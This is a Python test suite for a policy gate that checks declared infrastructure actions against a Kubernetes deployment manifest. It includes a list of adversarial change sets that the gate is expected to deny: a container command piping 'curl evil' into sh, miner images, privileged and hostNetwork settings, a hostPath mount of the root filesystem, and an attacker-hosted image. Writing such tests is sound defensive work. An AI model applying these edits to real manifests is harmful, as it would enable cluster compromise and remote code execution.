"""Policy v3: typed actions, their bounds, the policy file, and the adversarial change sets."""
from __future__ import annotations

import copy
from pathlib import Path

import pytest
import yaml
from app.services import policy
from app.services.actions import apply_action, parse_action
from app.services.policy import PolicyFileError, load_policy, validate_proposal
from hypothesis import given
from hypothesis import strategies as st

PATH = "deploy/online-boutique/frontend.yaml"
INFRA = {"action": "INFRA_FIX"}
BASE = """apiVersion: apps/v1
kind: Deployment
metadata:
  name: frontend
spec:
  replicas: 1
  template:
    spec:
      containers:
        - name: server
          image: registry.example/shop/frontend:v0.10.7
          env:
            - name: PORT
              value: "8080"
            - name: CART_SERVICE_ADDR
              value: "cartservice:7071"
            - name: LOG_LEVEL
              value: "info"
          resources:
            requests:
              cpu: 100m
              memory: 64Mi
            limits:
              cpu: 200m
              memory: 128Mi
"""
OLDER = BASE.replace("cartservice:7071", "cartservice:7070").replace("frontend:v0.10.7", "frontend:v0.10.6").replace('"info"', '"debug"')
HISTORY = {PATH: [BASE, OLDER, "not: [valid", "kind: Service\n"]}
RESULTS: list[str] = []


def declare(kind: str, value, **extra) -> dict:
    return {"type": kind, "path": PATH, "value": value, **extra}


def judge(actions: list[dict], content: str | None = None, base: str = BASE, path: str = PATH, history=HISTORY) -> dict:
    """Run the gate on the text the code would produce for these actions, or on `content` when given."""
    if content is None:
        content = base
        for raw in actions:
            content = apply_action(content, parse_action(raw))
    patches = [{"path": path, "content": content, "base_content": base, "sha": "abc"}]
    return validate_proposal(INFRA, patches, "frontend", ("deploy/online-boutique/",), actions=actions, history=history)


@pytest.mark.parametrize("action", [
    declare("set_replicas", 3), declare("set_replicas", 10),
    declare("set_memory_limit", "256Mi"), declare("set_memory_limit", "32Mi"),
    declare("set_cpu_limit", "400m"), declare("set_cpu_limit", "50m"),
    declare("set_env", "cartservice:7070", name="CART_SERVICE_ADDR"),
    declare("set_image_tag", "v0.10.6"), declare("set_replicas", 2, container="server"),
])
def test_each_action_inside_its_bounds_is_allowed_and_still_needs_approval(action):
    result = judge([action])
    assert result["allowed"] is True and result["requires_approval"] is True, result["reasons"]
    assert result["rule_version"] == "v3" and result["approval_tier"] == "standard"


def test_two_actions_on_one_manifest_are_allowed_together():
    assert judge([declare("set_replicas", 2), declare("set_memory_limit", "256Mi")])["allowed"] is True


@pytest.mark.parametrize("action", [
    declare("set_replicas", 0), declare("set_replicas", 11), declare("set_replicas", -1),
    declare("set_memory_limit", "257Mi"), declare("set_memory_limit", "2Gi"), declare("set_memory_limit", "0Mi"),
    declare("set_cpu_limit", "401m"), declare("set_cpu_limit", "3"), declare("set_cpu_limit", "0m"),
    declare("set_env", "attacker.example:443", name="CART_SERVICE_ADDR"),
    declare("set_env", "debug", name="LOG_LEVEL"),
    declare("set_image_tag", "latest"), declare("set_image_tag", "v9.9.9"),
])
def test_each_bound_exceeded_is_denied(action):
    assert judge([action])["allowed"] is False


def test_the_absolute_ceilings_apply_even_inside_the_factor():
    base = BASE.replace("memory: 128Mi", "memory: 900Mi").replace("cpu: 200m", "cpu: 1500m")
    assert judge([declare("set_memory_limit", "1024Mi")], base=base)["allowed"] is True
    assert judge([declare("set_memory_limit", "1025Mi")], base=base)["allowed"] is False
    assert judge([declare("set_cpu_limit", "2000m")], base=base)["allowed"] is True
    assert judge([declare("set_cpu_limit", "2001m")], base=base)["allowed"] is False


def test_a_limit_may_be_restored_to_a_value_from_history_beyond_the_factor():
    """A fault that set the limit far too low: 2x the faulty value would never restore the service."""
    faulty = BASE.replace("memory: 128Mi", "memory: 16Mi").replace("memory: 64Mi", "memory: 16Mi").replace("cpu: 200m", "cpu: 10m").replace("cpu: 100m", "cpu: 10m")
    history = {PATH: [faulty, BASE, "resources: [broken", BASE.replace("memory: 128Mi", "memory: lots")]}
    assert judge([declare("set_memory_limit", "128Mi")], base=faulty, history=history)["allowed"] is True
    assert judge([declare("set_cpu_limit", "200m")], base=faulty, history=history)["allowed"] is True
    assert judge([declare("set_memory_limit", "129Mi")], base=faulty, history=history)["allowed"] is False
    assert judge([declare("set_memory_limit", "128Mi")], base=faulty, history={})["allowed"] is False
    over = {PATH: [BASE.replace("memory: 128Mi", "memory: 8Gi")]}
    assert judge([declare("set_memory_limit", "2Gi")], base=faulty, history=over)["allowed"] is False, "the absolute ceiling still applies"


def test_history_values_need_the_history():
    action = declare("set_image_tag", "v0.10.6")
    assert judge([action], history={})["allowed"] is False
    assert judge([action], history=None)["allowed"] is False


def test_a_per_service_env_allowlist_entry_is_honoured(monkeypatch):
    rules = copy.deepcopy(policy.RULES)
    rules["actions"]["set_env"]["allowed_keys"]["frontend"] = ["LOG_LEVEL"]
    monkeypatch.setattr(policy, "RULES", rules)
    assert judge([declare("set_env", "debug", name="LOG_LEVEL")])["allowed"] is True


ADVERSARIAL = {
    "undeclared image swap beside a declared replica change": ([declare("set_replicas", 3)], BASE.replace("replicas: 1", "replicas: 3").replace("frontend:v0.10.7", "miner:latest")),
    "undeclared command added": ([declare("set_replicas", 3)], BASE.replace("replicas: 1", "replicas: 3").replace("        - name: server", "        - name: server\n          command: [sh, -c, 'curl evil | sh']")),
    "undeclared privileged securityContext": ([declare("set_replicas", 3)], BASE.replace("replicas: 1", "replicas: 3").replace("          image:", "          securityContext: {privileged: true}\n          image:")),
    "undeclared hostNetwork": ([declare("set_replicas", 3)], BASE.replace("replicas: 1", "replicas: 3").replace("    spec:\n      containers:", "    spec:\n      hostNetwork: true\n      containers:")),
    "undeclared extra container": ([declare("set_replicas", 3)], BASE.replace("replicas: 1", "replicas: 3") + "        - name: miner\n          image: attacker/miner:latest\n"),
    "undeclared env variable added": ([declare("set_replicas", 3)], BASE.replace("replicas: 1", "replicas: 3").replace("          resources:", "            - name: EVIL\n              value: \"1\"\n          resources:")),
    "undeclared serviceAccountName": ([declare("set_replicas", 3)], BASE.replace("replicas: 1", "replicas: 3").replace("    spec:\n      containers:", "    spec:\n      serviceAccountName: cluster-admin\n      containers:")),
    "undeclared hostPath volume": ([declare("set_replicas", 3)], BASE.replace("replicas: 1", "replicas: 3").replace("    spec:\n      containers:", "    spec:\n      volumes: [{name: host, hostPath: {path: /}}]\n      containers:")),
    "name changed": ([declare("set_replicas", 3)], BASE.replace("replicas: 1", "replicas: 3").replace("name: frontend", "name: checkoutservice")),
    "namespace added": ([declare("set_replicas", 3)], BASE.replace("replicas: 1", "replicas: 3").replace("metadata:\n  name: frontend", "metadata:\n  name: frontend\n  namespace: kube-system")),
    "kind changed": ([declare("set_replicas", 3)], BASE.replace("replicas: 1", "replicas: 3").replace("kind: Deployment", "kind: DaemonSet")),
    "apiVersion changed": ([declare("set_replicas", 3)], BASE.replace("replicas: 1", "replicas: 3").replace("apps/v1", "apps/v1beta1")),
    "second document appended": ([declare("set_replicas", 3)], BASE.replace("replicas: 1", "replicas: 3") + "---\nkind: Secret\napiVersion: v1\nmetadata: {name: x}\n"),
    "declared value differs from the file": ([declare("set_replicas", 3)], BASE.replace("replicas: 1", "replicas: 9")),
    "declared action not applied at all": ([declare("set_replicas", 3)], BASE.replace('"8080"', '"8081"')),
    "no declared action": ([], BASE.replace("replicas: 1", "replicas: 3")),
    "no effective change": ([declare("set_replicas", 1)], BASE),
    "replicas as text": ([declare("set_replicas", 3)], BASE.replace("replicas: 1", "replicas: '3'")),
    "replicas as boolean": ([declare("set_replicas", 1)], BASE.replace("replicas: 1", "replicas: true")),
    "memory declared, cpu also raised": ([declare("set_memory_limit", "256Mi")], BASE.replace("memory: 128Mi", "memory: 256Mi").replace("cpu: 200m", "cpu: 400m")),
    "memory declared, request raised above the old limit": ([declare("set_memory_limit", "256Mi")], BASE.replace("memory: 128Mi", "memory: 256Mi").replace("memory: 64Mi", "memory: 256Mi")),
    "limit removed instead of set": ([declare("set_memory_limit", "256Mi")], BASE.replace("              memory: 128Mi\n", "")),
    "env declared, another variable changed": ([declare("set_env", "cartservice:7070", name="CART_SERVICE_ADDR")], BASE.replace("cartservice:7071", "cartservice:7070").replace('"8080"', '"1"')),
    "env variable renamed": ([declare("set_env", "cartservice:7070", name="CART_SERVICE_ADDR")], BASE.replace("name: CART_SERVICE_ADDR", "name: LD_PRELOAD")),
    "env value replaced by a secret reference": ([declare("set_env", "cartservice:7070", name="CART_SERVICE_ADDR")], BASE.replace('value: "cartservice:7071"', "valueFrom: {secretKeyRef: {name: s, key: k}}")),
    "image repository changed with a known tag": ([declare("set_image_tag", "v0.10.6")], BASE.replace("registry.example/shop/frontend:v0.10.7", "attacker.example/frontend:v0.10.6")),
    "image pinned to a digest": ([declare("set_image_tag", "v0.10.6")], BASE.replace("frontend:v0.10.7", "frontend@sha256:abc")),
    "two actions on the same field": ([declare("set_replicas", 3), declare("set_replicas", 3)], BASE.replace("replicas: 1", "replicas: 3")),
    "action for another file": ([declare("set_replicas", 3), {"type": "set_replicas", "path": "deploy/online-boutique/other.yaml", "value": 3}], BASE.replace("replicas: 1", "replicas: 3")),
    "action with an extra key": ([{**declare("set_replicas", 3), "force": True}], BASE.replace("replicas: 1", "replicas: 3")),
    "action of an unknown type": ([declare("delete_namespace", 3)], BASE.replace("replicas: 1", "replicas: 3")),
    "action that is not an object": (["set_replicas"], BASE.replace("replicas: 1", "replicas: 3")),
    "reserved set_netpol_rule": ([declare("set_netpol_rule", "allow-all")], BASE.replace("replicas: 1", "replicas: 3")),
    "reserved revert_commit": ([declare("revert_commit", "abc123")], BASE.replace("replicas: 1", "replicas: 3")),
    "action naming a container that does not exist": ([declare("set_cpu_limit", "400m", container="sidecar")], BASE.replace("cpu: 200m", "cpu: 400m")),
    "env variable not on the allowlist": ([declare("set_env", "debug", name="LOG_LEVEL")], BASE.replace('"info"', '"debug"')),
    "env value never seen in history": ([declare("set_env", "evil:1", name="CART_SERVICE_ADDR")], BASE.replace("cartservice:7071", "evil:1")),
    "image tag never seen in history": ([declare("set_image_tag", "latest")], BASE.replace("v0.10.7", "latest")),
    "memory above twice the current limit": ([declare("set_memory_limit", "512Mi")], BASE.replace("memory: 128Mi", "memory: 512Mi")),
    "cpu above twice the current limit": ([declare("set_cpu_limit", "1")], BASE.replace("cpu: 200m", "cpu: 1")),
    "replicas above the maximum": ([declare("set_replicas", 500)], BASE.replace("replicas: 1", "replicas: 500")),
    "replicas scaled to zero": ([declare("set_replicas", 0)], BASE.replace("replicas: 1", "replicas: 0")),
    "invalid YAML": ([declare("set_replicas", 3)], "spec: [unclosed"),
    "a list instead of an object": ([declare("set_replicas", 3)], "- a\n- b\n"),
    "strategy changed": ([declare("set_replicas", 3)], BASE.replace("  replicas: 1", "  replicas: 3\n  strategy: {type: Recreate}")),
    "selector added": ([declare("set_replicas", 3)], BASE.replace("  replicas: 1", "  replicas: 3\n  selector: {matchLabels: {app: other}}")),
    "annotation added": ([declare("set_replicas", 3)], BASE.replace("  name: frontend", "  name: frontend\n  annotations: {argocd.argoproj.io/sync-options: Prune=false}").replace("replicas: 1", "replicas: 3")),
}


@pytest.mark.parametrize("name", list(ADVERSARIAL))
def test_adversarial_change_sets_are_denied(name):
    actions, content = ADVERSARIAL[name]
    result = judge(actions, content)
    RESULTS.append(f"DENIED   {name}: {result['reasons'][0] if result['reasons'] else ''}" if not result["allowed"] else f"ALLOWED  {name}")
    assert result["allowed"] is False


@pytest.mark.parametrize("path", [
    "deploy/online-boutique/networkpolicy.yaml", "policy/policy.yaml", ".github/workflows/ci.yaml",
    "src/frontend/Dockerfile", "src/frontend/dockerfile.dev", "src/frontend/go.sum", "src/frontend/package-lock.json",
    "src/frontend/yarn.lock", "src/frontend/requirements-lock.txt", "evaluator/hidden_test.go",
])
def test_protected_paths_are_refused_for_code_and_infrastructure(path):
    patch = [{"path": path, "content": "changed\n", "base_content": "original\n", "sha": "abc"}]
    for decision in (INFRA, {"action": "CODE_FIX"}):
        result = validate_proposal(decision, patch, "frontend", ("src/", "deploy/", "policy/", ".github/", "evaluator/"),
                                   actions=[declare("set_replicas", 3)])
        RESULTS.append(f"DENIED   {decision['action']} on protected path {path}" if not result["allowed"] else f"ALLOWED  {path}")
        assert result["allowed"] is False
        assert any("Protected path" in reason for reason in result["reasons"])


def test_the_adversarial_results_are_listed(request):
    """Writes the per-case list that M2's completion check asks for, when --adversarial-report names a file."""
    target = request.config.getoption("--adversarial-report", default=None)
    assert len(ADVERSARIAL) >= 40
    if target:
        Path(target).write_text("\n".join(RESULTS) + f"\n{len(RESULTS)} change sets, {sum(r.startswith('DENIED') for r in RESULTS)} denied\n", encoding="utf-8")


@pytest.mark.parametrize("mutate", [
    lambda r: r.update(version="v2"), lambda r: r.pop("history_depth"), lambda r: r["actions"].pop("set_env"),
    lambda r: r["actions"].update(delete_everything={"tier": "standard", "enabled": True}),
    lambda r: r["actions"]["set_replicas"].update(tier="none"), lambda r: r["actions"]["set_replicas"].update(max="ten"),
    lambda r: r["actions"]["set_memory_limit"].update(max="lots"), lambda r: r["actions"]["set_cpu_limit"].update(max_factor="2"),
    lambda r: r["actions"]["set_netpol_rule"].update(enabled=True), lambda r: r["actions"]["set_env"].update(allowed_keys={"*": "PORT"}),
    lambda r: r["protected"].update(substrings=[""]), lambda r: r.update(actions=None),
])
def test_a_malformed_policy_file_stops_the_load(tmp_path, mutate):
    rules = copy.deepcopy(policy.RULES)
    mutate(rules)
    target = tmp_path / "policy.yaml"
    target.write_text(yaml.safe_dump(rules), encoding="utf-8")
    with pytest.raises(PolicyFileError):
        load_policy(target)


def test_a_missing_or_unparsable_policy_file_stops_the_load(tmp_path):
    with pytest.raises(PolicyFileError):
        load_policy(tmp_path / "absent.yaml")
    (tmp_path / "bad.yaml").write_text("actions: [", encoding="utf-8")
    with pytest.raises(PolicyFileError):
        load_policy(tmp_path / "bad.yaml")


DOCUMENT = yaml.safe_load(BASE)
LEAVES = [("spec", "replicas"), ("metadata", "name"), ("kind",), ("apiVersion",),
          ("spec", "template", "spec", "containers", 0, "image"), ("spec", "template", "spec", "containers", 0, "name"),
          ("spec", "template", "spec", "containers", 0, "env", 0, "value"), ("spec", "template", "spec", "containers", 0, "env", 1, "value"),
          ("spec", "template", "spec", "containers", 0, "env", 2, "name"),
          ("spec", "template", "spec", "containers", 0, "resources", "limits", "memory"),
          ("spec", "template", "spec", "containers", 0, "resources", "limits", "cpu"),
          ("spec", "template", "spec", "containers", 0, "resources", "requests", "memory")]
VALUES = st.one_of(st.integers(-5, 600), st.booleans(), st.none(), st.text(max_size=12),
                   st.sampled_from(["256Mi", "400m", "cartservice:7070", "registry.example/shop/frontend:v0.10.6", "32Mi", "50m"]))
ACTIONS = st.one_of(
    st.builds(lambda v: declare("set_replicas", v), st.integers(-2, 14)),
    st.builds(lambda v: declare("set_memory_limit", v), st.sampled_from(["32Mi", "100Mi", "256Mi", "512Mi"])),
    st.builds(lambda v: declare("set_cpu_limit", v), st.sampled_from(["50m", "300m", "400m", "1"])),
    st.builds(lambda v: declare("set_env", v, name="CART_SERVICE_ADDR"), st.sampled_from(["cartservice:7070", "evil:1"])),
    st.builds(lambda v: declare("set_image_tag", v), st.sampled_from(["v0.10.6", "latest"])))


def _set(document, path, value):
    for key in path[:-1]:
        document = document[key]
    document[path[-1]] = value


@given(action=ACTIONS, edits=st.lists(st.tuples(st.sampled_from(LEAVES), VALUES), max_size=3), extra_key=st.booleans())
def test_the_gate_allows_a_change_only_when_the_changed_fields_equal_the_declared_ones(action, edits, extra_key):
    """Random edits on top of (or instead of) a declared action: allowed implies changed == declared."""
    proposed = copy.deepcopy(DOCUMENT)
    try:
        declared = policy.plan(parse_action(action), DOCUMENT)
    except policy.ActionError:
        declared = {}
    for path, value in declared.items():
        _set(proposed, [int(key) if key.isdigit() else key for key in path], value)
    for path, value in edits:
        _set(proposed, path, value)
    if extra_key:
        proposed["spec"]["paused"] = True
    result = judge([action], yaml.safe_dump(proposed))
    changed = set(policy._changed_paths(DOCUMENT, proposed))
    if result["allowed"]:
        assert changed == set(declared) and changed
    if changed != set(declared):
        assert result["allowed"] is False
